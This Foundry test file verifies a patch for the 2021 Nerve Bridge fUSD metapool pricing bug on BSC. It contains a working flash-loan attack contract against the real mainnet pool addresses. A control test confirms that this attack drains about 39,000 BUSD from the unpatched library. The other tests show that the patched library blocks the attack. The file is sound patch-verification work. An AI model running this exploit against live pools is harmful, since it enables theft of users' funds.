// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Nerve Bridge fUSD metapool drain (BSC, Nov 2021).
//
// MetaSwap (EIP-1167 clone 0xd0fBF0... of logic 0xf642f2...) delegatecalls the MetaSwapUtils
// library at 0x91d1dB... . Its _calculateSwap() prices the base-pool LP token (index 1) with
// `xp`, which is the LP balance multiplied by the base pool's virtual price, but the dx it adds
// and the dy it returns for that token are raw LP amounts. Swapping fUSD -> nerve3LP therefore
// pays out `virtualPrice` times too many LP tokens; swapUnderlying() does apply the virtual
// price, so the round trip swap -> removeLiquidityOneToken -> swapUnderlying gains fUSD.
//
// The fix (patch/src/contracts/meta/MetaSwapUtils.sol, Saddle's fix of the same library) scales
// dx up and dy down by the virtual price when the base LP token is swapped in or out.
// MetaSwapUtils is verified on BscScan as part of the MetaSwap sources but the Playground bundle
// has no source view for it, so this is a forge-only patch: patch/build-runtime.py compiles the
// patched library with the explorer's settings (solc 0.6.12, 10000 runs) into
// patch/runtime/<lib>.hex, which the patched tests etch over the deployed library.
//
// Run: _shared/run_poc.sh 2021-12-NerveBridge_exp -vv

interface IFortubeP {
    function flashloan(address receiver, address token, uint256 amount, bytes memory params) external;
}

interface IMetaSwapP {
    function swap(uint8 i, uint8 j, uint256 dx, uint256 minDy, uint256 deadline) external returns (uint256);
    function swapUnderlying(uint8 i, uint8 j, uint256 dx, uint256 minDy, uint256 deadline) external returns (uint256);
    function calculateSwap(uint8 i, uint8 j, uint256 dx) external view returns (uint256);
    function getTokenBalance(uint8 index) external view returns (uint256);
    function metaSwapStorage() external view returns (address baseSwap, uint256 baseVirtualPrice, uint256 lastUpdated);
}

interface IBaseSwapP {
    function removeLiquidityOneToken(uint256 tokenAmount, uint8 tokenIndex, uint256 minAmount, uint256 deadline)
        external
        returns (uint256);
    function getVirtualPrice() external view returns (uint256);
}

address constant FORTUBE = 0x0cEA0832e9cdBb5D476040D58Ea07ecfbeBB7672;
address constant FORTUBE_VAULT = 0xc78248D676DeBB4597e88071D3d889eCA70E5469;
address constant NERVE3LP = 0xf2511b5E4FB0e5E2d123004b672BA14850478C14;
address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
address constant FUSD = 0x049d68029688eAbF473097a2fC38ef61633A3C7A;
address constant FUSD_POOL = 0x556ea0b4c06D043806859c9490072FaadC104b63; // Ellipsis
address constant METASWAP = 0xd0fBF0A224563D5fFc8A57e4fdA6Ae080EbCf3D3;
address constant NERVE3POOL = 0x1B3771a66ee31180906972580adE9b81AFc5fCDc;
address constant METASWAP_UTILS = 0x91d1DBE983fBCbBAC198D5310f1d0C249bb54E65; // linked library
string constant PATCHED_RUNTIME = "patch/runtime/0x91d1dbe983fbcbbac198d5310f1d0c249bb54e65.hex";

/// The PoC's attack (test/NerveBridge_exp.sol testExp + executeOperation + swap), moved into a
/// contract so it can run against both the original and the patched library. Profit stays here.
contract NerveAttack {
    function run() external {
        IFortubeP(FORTUBE).flashloan(address(this), BUSD, 50_000 ether, "0x");
    }

    function executeOperation(address, uint256 amount, uint256 fee, bytes calldata) external {
        IERC20(BUSD).approve(FUSD_POOL, type(uint256).max);
        IERC20(FUSD).approve(METASWAP, type(uint256).max);
        IERC20(NERVE3LP).approve(NERVE3POOL, type(uint256).max);
        IERC20(BUSD).approve(METASWAP, type(uint256).max);
        IERC20(FUSD).approve(FUSD_POOL, type(uint256).max);
        IcurveYSwap(FUSD_POOL).exchange_underlying(1, 0, IERC20(BUSD).balanceOf(address(this)), 1);
        for (uint8 i = 0; i < 7; i++) {
            IMetaSwapP(METASWAP).swap(0, 1, IERC20(FUSD).balanceOf(address(this)), 1, block.timestamp);
            IBaseSwapP(NERVE3POOL).removeLiquidityOneToken(
                IERC20(NERVE3LP).balanceOf(address(this)), 0, 1, block.timestamp
            );
            IMetaSwapP(METASWAP).swapUnderlying(1, 0, IERC20(BUSD).balanceOf(address(this)), 1, block.timestamp);
        }
        IcurveYSwap(FUSD_POOL).exchange_underlying(0, 1, IERC20(FUSD).balanceOf(address(this)), 1);
        IERC20(BUSD).transfer(FORTUBE_VAULT, amount + fee);
    }
}

contract NerveBridgePatchTest is Test {
    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 12_653_565);
    }

    function _applyPatch() internal {
        vm.etch(METASWAP_UTILS, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _metaFusd() internal view returns (uint256) {
        return IMetaSwapP(METASWAP).getTokenBalance(0);
    }

    // Control: on the original library the PoC's attack keeps ~39,052 BUSD and drains the
    // metapool's fUSD side.
    function test_vulnerable_drainsMetapool() public {
        uint256 fusdBefore = _metaFusd();
        NerveAttack attack = new NerveAttack();
        attack.run();
        uint256 profit = IERC20(BUSD).balanceOf(address(attack));
        uint256 fusdAfter = _metaFusd();
        emit log_named_decimal_uint("attacker BUSD profit", profit, 18);
        emit log_named_decimal_uint("metapool fUSD before", fusdBefore, 6);
        emit log_named_decimal_uint("metapool fUSD after ", fusdAfter, 6);
        assertEq(profit, 39_052_281_274_204_486_680_552);
        assertLt(fusdAfter, fusdBefore - 80_000e6);
    }

    // Same attack, same block, patched library: the round trip loses value on every loop, the
    // attacker cannot repay the flash loan, and the whole transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 fusdBefore = _metaFusd();
        uint256 lpBefore = IMetaSwapP(METASWAP).getTokenBalance(1);
        uint256 metaFusdTokens = IERC20(FUSD).balanceOf(METASWAP);
        NerveAttack attack = new NerveAttack();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attack.run();
        assertEq(IERC20(BUSD).balanceOf(address(attack)), 0, "attacker kept BUSD");
        assertEq(_metaFusd(), fusdBefore, "metapool fUSD changed");
        assertEq(IMetaSwapP(METASWAP).getTokenBalance(1), lpBefore, "metapool LP changed");
        assertEq(IERC20(FUSD).balanceOf(METASWAP), metaFusdTokens);
        emit log_named_decimal_uint("metapool fUSD kept", fusdBefore, 6);
    }

    // One loop of the attack (swap -> removeLiquidityOneToken -> swapUnderlying) by a plain user
    // against the patched library: it now returns less fUSD than it spent.
    function test_patched_roundTripLosesValue() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(FUSD, user, 50_000e6);
        vm.startPrank(user);
        IERC20(FUSD).approve(METASWAP, type(uint256).max);
        IERC20(NERVE3LP).approve(NERVE3POOL, type(uint256).max);
        IERC20(BUSD).approve(METASWAP, type(uint256).max);
        uint256 fusdIn = IERC20(FUSD).balanceOf(user);
        IMetaSwapP(METASWAP).swap(0, 1, fusdIn, 1, block.timestamp);
        IBaseSwapP(NERVE3POOL).removeLiquidityOneToken(IERC20(NERVE3LP).balanceOf(user), 0, 1, block.timestamp);
        IMetaSwapP(METASWAP).swapUnderlying(1, 0, IERC20(BUSD).balanceOf(user), 1, block.timestamp);
        vm.stopPrank();
        uint256 fusdOut = IERC20(FUSD).balanceOf(user);
        emit log_named_decimal_uint("round trip fUSD in ", fusdIn, 6);
        emit log_named_decimal_uint("round trip fUSD out", fusdOut, 6);
        assertLt(fusdOut, fusdIn, "round trip still profitable");
    }

    // Honest swaps through the patched library: fUSD -> nerve3LP pays the LP's fair value at the
    // pool's virtual price, matches calculateSwap(), and the reverse swap works.
    function test_patched_swapPricesLpAtVirtualPrice() public {
        address user = makeAddr("lp-buyer");
        uint256 fusdIn = 10_000e6;
        uint256 originalQuote = IMetaSwapP(METASWAP).calculateSwap(0, 1, fusdIn); // unpatched library
        _applyPatch();
        deal(FUSD, user, fusdIn);
        uint256 quote = IMetaSwapP(METASWAP).calculateSwap(0, 1, fusdIn);
        vm.startPrank(user);
        IERC20(FUSD).approve(METASWAP, type(uint256).max);
        IERC20(NERVE3LP).approve(METASWAP, type(uint256).max);
        uint256 lpOut = IMetaSwapP(METASWAP).swap(0, 1, fusdIn, 1, block.timestamp);
        (, uint256 vp,) = IMetaSwapP(METASWAP).metaSwapStorage();
        emit log_named_decimal_uint("LP out for 10,000 fUSD", lpOut, 18);
        emit log_named_decimal_uint("base virtual price  ", vp, 18);
        assertEq(lpOut, quote, "swap != calculateSwap");
        assertEq(IERC20(NERVE3LP).balanceOf(user), lpOut);
        emit log_named_decimal_uint("LP the original paid  ", originalQuote, 18);
        // the original paid the same curve output in LP units without dividing by the virtual price
        assertApproxEqAbs(originalQuote, lpOut * vp / 1e18, 1e6);
        // value of the LP at the virtual price is at most the fUSD paid, less fee and slippage (< 2%)
        uint256 lpValue = lpOut * vp / 1e18;
        assertLe(lpValue, 10_000e18);
        assertGt(lpValue, 9_800e18);
        uint256 fusdBack = IMetaSwapP(METASWAP).swap(1, 0, lpOut, 1, block.timestamp);
        vm.stopPrank();
        emit log_named_decimal_uint("fUSD back for that LP", fusdBack, 6);
        assertLe(fusdBack, fusdIn);
        assertGt(fusdBack, 9_800e6);
    }
}
